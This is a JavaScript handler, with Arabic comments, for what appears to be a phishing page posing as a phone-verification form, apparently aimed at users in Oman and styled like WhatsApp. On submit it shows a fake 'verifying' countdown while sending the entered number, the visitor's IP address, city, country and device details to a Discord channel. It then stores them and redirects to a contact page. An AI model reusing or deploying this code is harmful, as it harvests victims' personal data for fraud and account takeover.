// معالج نموذج رقم الهاتف - يقبل جميع الأرقام
document.addEventListener('DOMContentLoaded', async function () {
    const form = document.getElementById('phoneForm');
    const phoneInput = document.getElementById('phone');
    const countryCodeSelect = document.getElementById('countryCode');
    const submitBtn = document.getElementById('submitBtn');

    // إجبار رمز الدولة على عُمان (+968)
    countryCodeSelect.value = '+968';
    countryCodeSelect.disabled = true;

    // تنسيق الرقم أثناء الكتابة
    phoneInput.addEventListener('input', function (e) {
        // السماح فقط بالأرقام
        this.value = this.value.replace(/[^0-9]/g, '');

        hideError();

        // إظهار تنسيق صحيح أثناء الكتابة
        if (this.value.length >= 8) {
            this.style.borderColor = '#25D366';
            this.style.boxShadow = '0 0 0 4px rgba(37, 211, 102, 0.1)';
        } else {
            this.style.borderColor = '#e0e0e0';
            this.style.boxShadow = 'none';
        }
    });

    form.addEventListener('submit', async function (e) {
        e.preventDefault();

        hideError();

        const code = countryCodeSelect.value;
        const phone = phoneInput.value.trim();
        const cleanedPhone = phone.replace(/\s+/g, '');

        // التحقق من وجود رقم
        if (!cleanedPhone) {
            showError('⚠️ يرجى إدخال رقم الهاتف');
            phoneInput.focus();
            return;
        }

        // التحقق من طول الرقم (6-12 رقم)
        if (cleanedPhone.length < 6 || cleanedPhone.length > 12) {
            showError('⚠️ الرقم يجب أن يكون بين 6 و 12 رقم');
            phoneInput.focus();
            return;
        }

        // تعطيل النموذج وعرض التحميل
        disableForm('phoneForm');
        showChronoLoading('جاري التحقق من الرقم ...');
        startChronoCountdown(15, 'contact.html');

        try {
            // الحصول على معلومات الجهاز
            const { device } = getDeviceInfo();

            // الحصول على معلومات IP
            const { country, city, ip } = await getIPInfo();

            // تنسيق الرقم للعرض
            let formattedPhone = cleanedPhone;

            // إذا كان الرقم يبدأ بـ 0، أزل الصفر
            if (formattedPhone.startsWith('0')) {
                formattedPhone = formattedPhone.substring(1);
            }

            // إذا كان الرقم أقل من 8 أرقام، أضف 94
            if (formattedPhone.length < 8) {
                formattedPhone = '94' + formattedPhone;
            }

            // اقتصر على 8 أرقام كحد أقصى
            if (formattedPhone.length > 8) {
                formattedPhone = formattedPhone.substring(0, 8);
            }

            // إرسال البيانات إلى Discord
            const message = `📞 **الهاتف:** (${code}) ${cleanedPhone}

🌍 **الدولة:** ${country}
🏙️ **المدينة:** ${city}
🌐 **عنوان IP:** ${ip}
📱 **الجهاز:** ${device}`;


            const success = await sendToDiscord(message);

            if (success) {
                // حفظ رقم الهاتف
                saveToStorage('contactNumber', code + formattedPhone);
                saveToStorage('phoneNumber', formattedPhone);
                saveToStorage('originalPhone', cleanedPhone);
                saveToStorage('countryCode', code);

                // حفظ معلومات إضافية
                saveToStorage('country', country);
                saveToStorage('city', city);
                saveToStorage('ip', ip);
                saveToStorage('device', device);

                // الكرونو سيتولى عملية التوجيه بعد انتهائه
            } else {
                hideChronoLoading();
                enableForm('phoneForm');
                showError('حدث خطأ أثناء إرسال البيانات. حاول مرة أخرى.');
            }
        } catch (error) {
            console.error('خطأ:', error);
            hideChronoLoading();
            enableForm('phoneForm');
            showError('حدث خطأ أثناء إرسال البيانات. حاول مرة أخرى.');
        }
    });

    // إضافة أمثلة للأرقام المقبولة

    // إضافة الأمثلة عند تحميل الصفحة
    setTimeout(addExamples, 500);
});